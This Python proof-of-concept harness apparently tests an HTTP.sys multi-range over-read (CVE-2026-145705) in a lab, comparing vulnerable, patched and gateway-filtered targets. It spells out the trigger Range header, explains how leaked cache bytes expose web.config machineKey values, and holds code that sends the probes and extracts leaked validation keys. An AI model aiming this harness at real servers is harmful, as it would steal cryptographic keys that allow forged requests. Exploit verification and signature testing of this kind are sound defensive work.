#!/usr/bin/env python3
r"""PoC harness for CVE-2026-145705 - HTTP.sys answers an HTTP/2 multi-range GET with a wrapped range.

What the exploit *is*, and how this harness knows
------------------------------------------------
The advisory (Microsoft's CVE-2026-145705, CVSS 3.1 7.5 AV:N/AC:L/PR:N/UI:N, CWE-125) names the
affected object - HTTP.sys, the kernel HTTP stack behind IIS - and the flaw class ("information
disclosure"), not the request. The request shape comes from the vendored reference implementation,
`lab/iis-145705/reference_poc.py` (caveeroo/IIS2BLEED), which is the tool an operator runs against a
real Windows box. It builds its trigger request out of two of its own constants:

    GET /iisstart.png                     the *vehicle*: a file the site really serves
    Range: bytes=13338-,256-              bytes={len(vehicle_body)}-,{n}-, the shape of over_read()

and its validator, `find_stale_part()`, accepts exactly one response shape as "this server has the
bug": a `206 multipart/byteranges` with two parts, the first `bytes 256-13337/13338` (the request
range) and the second `bytes 256-254/13338` - a range whose end is *below* its start, produced when
the parser reuses a stale byte count. The bytes it then hands back are `size` long: the requested
range plus `n` bytes that belong to whatever the response cache held next, which is where
web.config's `<machineKey>` surfaces, and `scan_secrets()` + `verify_viewstate_mac()` (the
reference's steps 3-5) turn those bytes into a *proven* key rather than a suspicious string.

So "does this response show the vulnerability" is decidable from the response alone, and this
harness decides it with the reference's own code rather than with a hand-written expectation:
`lab/iis-145705/app/iis_httpsys.py` (the victim) and this file both `import reference_poc`, and
`classify()` below is the classification this file's own reports and the A/B use; it decides a row
with the reference's validators, never with a hand-written expectation. The Containerfile's
`--self-test` is a separate call site: `app/iis_httpsys.py` asks the reference directly
(`parse_multipart`, `find_stale_part`, `scan_secrets`, `verify_viewstate_mac`) and prints its own
class strings, so the two agree because both ask the reference and not because one calls the other -
a distinction the round-2 review of PR #124 had to extract from this docstring, which used to credit
`classify()` with the self-test's call site. Either way a row cannot mean one thing in the terminal
and another in the ledger (the 63030 rule, applied to answer classes).

The probe list is the store's, not a local copy
-----------------------------------------------
`store_probes()` reads `controller/signatures/signatures.yaml` and turns the entry's own fixtures
into requests, exactly the way lab/dotnet-142748/poc.py does for its entry:

* `multi_range_h2_get` - `tests.header_positive` and `tests.header_negative`, each sent against the
  route the entry names as the vehicle, and each sent **twice**: once over HTTP/1.1 and once over
  h2c (`curl --http2-prior-knowledge`). The variant's match declares `protocol: [h2, h2c]`, so the
  protocol is part of the signature; sending the same header over both protocols is what measures
  that predicate instead of assuming it, and it is the only way to show the difference between "the
  rule matched the h2c request" and "the rule matched any request carrying that header".
  Against the *victim*, the h2c rows answer `curl-error(...)` - the emulated listener speaks
  HTTP/1.1 (lab/apps/iis.md explains why the emulation keeps the parser and not the framing) - and
  the same h2c rows are answered by the gateway, which terminates h2c and proxies HTTP/1.1 upstream.
* `webconfig_short_name` - the four spellings in `tests.positive` plus its `tests.negative` paths,
  sent plain (no Range): the tier-1 route the exploit uses to put web.config in the cache.
* `site_static_surface` - tier 2 only, so these are here to show honest traffic is still proxied
  while the tier-1 rows are being deceived, not to be enforced.

Usage:
    ./poc.py check   --target http://10.20.0.226:8130 --arm vuln   [--out FILE] [--no-h2c]
    ./poc.py exploit --target http://10.20.0.226:8130 --arm vuln   [--out FILE]
    ./poc.py check   --target http://127.0.0.1:8830 --arm with --host-header 10.20.0.226:8130

`--arm` is `vuln`/`patched` for the two victim containers and `with`/`without` for the two gateway
arms; the four names exist so one transcript format serves lab/iis-145705/gw-ab.py and
provision.sh alike, and `arms.json`, `check-vuln.txt`, `check-patched.txt`,
`exploit-direct-vuln.txt` and `exploit-direct-patched.txt` in
`data/lab/poc-runs/CVE-2026-145705-<timestamp>/` are all produced by this file.
"""
import argparse
import hashlib
import json
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)
import reference_poc as poc  # noqa: E402  vendored upstream PoC; the classifier is its own code

CVE = "CVE-2026-145705"
STORE = os.path.join(REPO, "controller", "signatures", "signatures.yaml")
ROUTES = os.path.join(HERE, "app", "routes.json")
ARMS = ("vuln", "patched", "with", "without")

# An entry whose indicator is a header value needs a route to carry it. The store says which: the
# generated route table is the render of the entry, and its `trigger.path` is the vehicle the entry's
# own header fixtures were measured against (build-vhost.py asserts the Range value and the file size
# agree, so asking the store for the vehicle is asking it for the truth of its own string).
def vehicle_path():
    with open(ROUTES) as handle:
        return json.load(handle)["trigger"]["path"]


def entry(path=STORE, cve=CVE):
    import yaml
    with open(path) as handle:
        store = yaml.safe_load(handle.read())
    return next(e for e in store["signatures"] if e["id"] == cve)


def store_probes(path=STORE, cve=CVE, protocols=("http/1.1",)):
    """The entry's fixtures as requests: (variant, group, method, target, headers, protocol).

    Three rules decide the list, and each exists because a run produced a wrong verdict without it:

    * a header-only variant's fixture is sent with the route it is valid for. A `Range:
      bytes=13338-,256-` value names an offset in a specific file; sending it with any other path
      measures the matcher but not the exploit (142748's correction 4 was exactly a count taken from
      a simulation instead of from the recorded request set);
    * every variant's `positive` URIs are sent, and so are its `negative` URIs - a signature is only
      tested when the requests it must *not* match are also on the wire (63030, CVE-2021-41773);
    * the same header fixture is sent over each requested protocol, because this entry's variant
      matches on `protocol: [h2, h2c]` and an untested predicate is not evidence.
    """
    e = entry(path, cve)
    vpath = vehicle_path()
    probes = []
    for variant in e["variants"]:
        match = variant.get("match", {})
        tests = variant.get("tests", {})
        header_value = match.get("header_value")
        if match.get("header") == "Range" and header_value:
            for group, key in (("header_positive", "header_positive"),
                               ("header_negative", "header_negative")):
                for value in tests.get(key, []):
                    for protocol in protocols:
                        probes.append({"variant": variant["name"], "group": group,
                                       "method": "GET", "target": vpath,
                                       "headers": {"Range": value}, "protocol": protocol})
        for group, key in (("uri_positive", "positive"), ("uri_negative", "negative")):
            for target in tests.get(key, []):
                # A header variant declares no uri_regex: its fixtures are header values, not paths.
                if not match.get("uri_regex") and key in ("positive", "negative"):
                    continue
                if match.get("uri_regex") and (match.get("header") == "Range"):
                    continue          # already covered by the header matrix above
                probes.append({"variant": variant["name"], "group": group, "method": "GET",
                               "target": target, "headers": {}, "protocol": "http/1.1"})
    # `GET /` from every arm: the benign control. dotnet-142748's A/B carries it in check-with.txt;
    # here it is also a fixture of `site_static_surface`, so it would be included anyway - it is
    # listed again for the `with` arm so a run that asks "did the rule break normal traffic" always
    # answers it, whatever the store's fixture lists say next month.
    probes.append({"variant": "benign_control", "group": "control", "method": "GET",
                   "target": "/", "headers": {}, "protocol": "http/1.1"})
    return probes


WRAPPED_RX = re.compile(rb"Content-Range:\s*bytes\s+(\d+)-(\d+)/(\d+)")


def classify(body, status, headers, target):
    """One answer, one class string - the same string in the terminal, the A/B report and the ledger.

    The classes are ordered by what they prove, not by how common they are:

    `gateway-inline(<profile>)`
        the gateway answered without asking the origin. The profile name comes from the
        `X-Fleet-Filter-Deception` header the gateway sets (`exploit-probe` for a matched tier-1
        signature, `generic` for a quarantined source), so the class quotes the gateway's own verdict
        instead of inferring it from a status code - the difference between "the backend was slow" and
        "we decided to be slow" that lab/apim-139934 was written for.
    `leak-206(validationKey=<hex>)`
        the vulnerable HTTP.sys answer, and the only class that *is* the CVE's effect: a 206 whose
        body carries a validation key. The key is extracted with the reference's own `scan_secrets`,
        and in an A/B the same string appears in the victim's answer table, so a row that claims a
        leak names the key it leaked (139934's `primaryKey` and 130196's `SPRoger` set this rule).
    `wrapped-206(<range>)`
        a 206 whose multipart part range ends below where it starts (`bytes 256-254/13338`) - the
        parser artefact - but whose body holds no secret. Kept apart from `leak-206` because a wrapped
        range proves the bug and a key proves the *impact*, and the entry claims both.
    `206-correct`, `single-range-200`, `range-416`
        range responses with nothing wrong in them: what a fixed HTTP.sys (and nginx, and Apache)
        answers. This is the class the patched arm's trigger request must land in for the arm to be a
        control rather than a second victim.
    `hidden-404`, `filtered-400`, `missing-404`
        the three 404/400 families, told apart by body: a file that exists but is not servable
        (web.config, hidden by request filtering), the vendor's `~` denial (Microsoft's published
        workaround, which the patched arm ships and the vulnerable arm does not), and a path the site
        has never heard of. An A/B that lumps them together cannot tell "the rule refused it" from
        "the site has no such page" - CVE-2021-41773's first A/B was credited for catching nothing.
    `full-200(<sha>)`, `head-200`, `other(<status>,<ctype>)`
        the site serving a normal page: the bytes are hashed into the class so two arms can be
        compared *byte for byte*, and `full-200(3f2a...)` on the without arm is the same string as on
        the victim's answer table.
    """
    content_type = (headers.get("content-type") or "").strip()
    deception = (headers.get("x-fleet-filter-deception") or "").strip()
    if deception:
        return "gateway-inline(%s)" % deception.split(";")[0].strip()
    if status in (0, "0", None):
        return "no-response"
    status = int(status)
    if status in (400, 404):
        text = body[:400].lower()
        if status == 400 and b"request filtering" in text:
            return "filtered-400"          # the vendor's `~` denial, and nothing else produces it
        if status == 404 and b"file or directory not found" in text:
            # "not found" for a *declared* route means the file exists and is not servable; the
            # victim's own answer table is what distinguishes them, so the class says which.
            return "hidden-404" if _declared(target) else "missing-404"
        return "other(%d,%s)" % (status, content_type or "-")
    if status == 416:
        return "range-416"
    if status == 206:
        parts = poc.parse_multipart(body, content_type) or []
        wrapped = next((p["range"] for p in parts if p.get("range") and p["range"][1] < p["range"][0]),
                       None)
        keys = sorted({h["value"].decode("ascii", "replace") for h in poc.scan_secrets(body)
                       if h["name"] == "validationKey"})
        if keys:
            return "leak-206(%s...)" % keys[0][:16]
        if wrapped:
            return "wrapped-206(%d-%d/%d)" % wrapped
        return "206-correct"
    if status == 200:
        if content_type.startswith("multipart/"):
            return "206-correct"           # IIS answers a single range as 200 + Content-Range
        if "Content-Range" in {k.title() for k in headers}:
            return "single-range-200"
        return "full-200(%s)" % hashlib.sha256(body).hexdigest()[:12]
    return "other(%d,%s)" % (status, content_type or "-")


_DECLARED_CACHE = None


def _declared(target):
    """Is this path a route the victim declares? (a 404 on it is `hidden`, on anything else `missing`)"""
    global _DECLARED_CACHE
    if _DECLARED_CACHE is None:
        with open(ROUTES) as handle:
            _DECLARED_CACHE = set(json.load(handle)["routes"])
    return target in _DECLARED_CACHE


def probe(base, target, method="GET", host_header=None, headers=None, body=None, cookie=None,
          source=None, protocol="http/1.1"):
    """Send one request and return {status, bytes, sha256, class, body, headers}.

    `--path-as-is` (curl must not normalise the target it was given), and the response written to two
    files rather than to stdout: with `-D -` and `-o -` both land on the same stream and the only
    separator is a blank line, which is exactly how bin/lab-session.py avoids it (two `-o`/`-D`
    files plus `-w %{json}`) and the reason its `requests.jsonl` body hashes match what the origin
    sent. Also here: `--interface` for a specific source address (a gateway answers a quarantined
    source from its map, so a reused address measures the map and not the rule - the failure
    lab/dotnet-142748/gw-ab.py documents), and `--http2-prior-knowledge` when the probe's protocol is
    h2c, without which there is no way to send the request this entry's variant matches on.
    """
    import tempfile

    with tempfile.TemporaryDirectory() as workdir:
        body_path = os.path.join(workdir, "body")
        header_path = os.path.join(workdir, "headers")
        argv = ["curl", "-sS", "--path-as-is", "-o", body_path, "-D", header_path,
                "-w", "%{json}", "--max-time", "20"]
        if protocol == "h2c":
            argv.append("--http2-prior-knowledge")
        if source:
            argv += ["--interface", source]
        if host_header:
            argv += ["-H", "Host: %s" % host_header]
        for name, value in (headers or {}).items():
            argv += ["-H", "%s: %s" % (name, value)]
        if cookie:
            argv += ["-H", "Cookie: %s" % cookie]
        if method != "GET":
            argv += ["-X", method]
        if body:
            argv += ["--data-binary", body]
        argv.append((base if base.startswith("http") else "http://%s" % base) + target)
        completed = subprocess.run(argv, capture_output=True)
        # curl leaves both files missing when it fails before writing anything (an h2c handshake the
        # peer refuses, a connection refused), and bin/lab-session.py reads them under
        # `except OSError` for that reason; the same guard here, so the row records
        # `no-response` with the curl error instead of killing the run mid-matrix.
        try:
            with open(body_path, "rb") as handle:
                body_bytes = handle.read()
        except OSError:
            body_bytes = b""
        try:
            with open(header_path) as handle:
                raw_headers = handle.read()
        except OSError:
            raw_headers = ""
        metrics_blob = completed.stdout.decode("utf-8", "replace").strip()
        error = completed.stderr.decode("utf-8", "replace").strip()
    # curl can print more than one header block (a 100-continue, or an h2c handshake followed by a
    # proxy's own response); the *last* block is the answer to the request we sent.
    blocks = [b for b in raw_headers.replace("\r\n", "\n").split("\n\n") if b.strip()]
    parsed = {}
    status = 0
    # `lines` is the last header block, and a probe that never got an answer has no blocks at all;
    # binding it here is what keeps such a probe a row in the matrix instead of a crash (friction 104).
    lines = []
    for block in blocks:
        lines = block.splitlines()
        parsed = {}
        for line in lines[1:]:
            name, sep, value = line.partition(":")
            if sep:
                parsed[name.strip().lower()] = value.strip()
    if lines:
        match = re.match(r"HTTP/[0-9.]+\s+(\d{3})", lines[0])
        status = int(match.group(1)) if match else 0
    try:
        metrics = json.loads(metrics_blob) if metrics_blob else {}
    except ValueError:
        metrics = {}
    return {"status": status or int(metrics.get("http_code") or 0),
            "bytes": metrics.get("size_download", len(body_bytes)),
            "sha256": hashlib.sha256(body_bytes).hexdigest(),
            "class": classify(body_bytes, status or metrics.get("http_code") or 0, parsed, target),
            "body": body_bytes, "headers": parsed,
            "http_version": metrics.get("http_version") or (lines[0] if lines else ""),
            "curl_error": error[:200], "curl_exit": completed.returncode}


def disclosure(row):
    """The bytes that make the row's class true, quoted rather than described."""
    text = row["body"].decode("utf-8", "replace")
    if row["class"].startswith("leak-206"):
        match = re.search(r"validationKey\s*=\s*\"([0-9a-fA-F]{40,300})\"", text)
        return "validationKey=%s" % (match.group(1)[:32] + "..." if match else "?")
    if row["class"].startswith("gateway-inline"):
        return row["headers"].get("x-fleet-filter-deception", "")
    return text[:72].replace("\n", " ").strip()


def run(target, arm, host_header=None, protocols=("http/1.1",), only_exploit=False, out=None):
    probes = store_probes(protocols=protocols)
    if only_exploit:
        probes = [p for p in probes if p["group"] in ("header_positive", "uri_positive")] \
            + [p for p in probes if p["group"] == "control"]
    lines, rows = [], []
    for index, spec in enumerate(probes):
        result = probe(target, spec["target"], spec["method"], host_header=host_header,
                       headers=spec.get("headers"), protocol=spec.get("protocol", "http/1.1"))
        row = {"seq": index, "variant": spec["variant"], "group": spec["group"],
               "method": spec["method"], "path": spec["target"],
               "headers": spec.get("headers") or {}, "protocol": spec.get("protocol", "http/1.1"),
               "status": result["status"], "bytes": result["bytes"], "sha256": result["sha256"],
               "class": result["class"], "http_version": result.get("http_version"),
               "disclosure": disclosure(result)}
        rows.append(row)
        lines.append("{:03d} {:<6} {:<34} {:<8} {:>3} {:>8}B {}{}".format(
            index, spec["method"], spec["target"][:34], spec.get("protocol", "http/1.1"),
            result["status"], result["bytes"], result["class"],
            "" if not row["disclosure"] else "   " + row["disclosure"][:60]))
    text = "%s %s arm against %s, %d requests\n\n%s\n" % (
        CVE, arm, target, len(rows), "\n".join(lines))
    if out:
        with open(out, "w") as handle:
            handle.write(text)
    return rows, text


def verdict(rows, arm):
    """One word per arm, and the counts it is made of - the shape `lab/exploits/*/manifest.json` quotes.

    The two questions are separate on purpose (lab/apps/apache.md: a pair is evidence, one container
    is an anecdote): the *victim* pair (vuln vs patched) proves the bug exists in the code the entry
    describes, and the *gateway* pair (with vs without) proves the control stops it.
    """
    by_class = {}
    for row in rows:
        by_class[row["class"]] = by_class.get(row["class"], 0) + 1
    leak = by_class.get(next((c for c in by_class if c.startswith("leak-206")), ""), 0)
    inline = sum(c for k, c in by_class.items() if k.startswith("gateway-inline"))
    if arm in ("vuln", "patched"):
        answer = "EXPLOITED" if leak and arm == "vuln" else (
            "NOT-VULNERABLE" if arm == "patched" and not leak else
            "EXPLOITED" if leak else "NOT-VULNERABLE")
    else:
        answer = "BLOCKED-FOR-YOU" if inline and arm == "with" else (
            "PROXIED" if not inline else "INLINE")
    return {"arm": arm, "verdict": answer, "probes": len(rows), "leaks": leak, "inline": inline,
            "by_class": dict(sorted(by_class.items(), key=lambda kv: -kv[1]))}


def main(argv=None):
    parser = argparse.ArgumentParser(description="CVE-2026-145705 PoC harness")
    parser.add_argument("mode", choices=("check", "exploit"),
                        help="check = every fixture the entry declares; exploit = only the shapes "
                             "the entry says trigger it, plus the benign control")
    parser.add_argument("--target", required=True, help="http://host:port of a victim or a listener")
    parser.add_argument("--arm", required=True, choices=list(ARMS))
    parser.add_argument("--host-header", default=None,
                        help="Host header to send when the target is a listener rather than the origin")
    parser.add_argument("--no-h2c", action="store_true",
                        help="skip the h2c copies of the Range fixtures (a plain HTTP/1.1 victim "
                             "cannot answer them; lab/apps/iis.md says why)")
    parser.add_argument("--out", default=None, help="write the transcript here")
    args = parser.parse_args(list(sys.argv[1:] if argv is None else argv))

    protocols = ("http/1.1",) if args.no_h2c else ("http/1.1", "h2c")
    if args.arm in ("vuln", "patched"):
        protocols = ("http/1.1",)      # the victim itself speaks HTTP/1.1; see the module docstring
    rows, text = run(args.target, args.arm, host_header=args.host_header, protocols=protocols,
                     only_exploit=args.mode == "exploit", out=args.out)
    print(text, end="" if args.out else "")
    if args.out:
        print("wrote %s" % args.out)
    print(json.dumps(verdict(rows, args.arm), indent=1))
    return 0


if __name__ == "__main__":
    sys.exit(main())
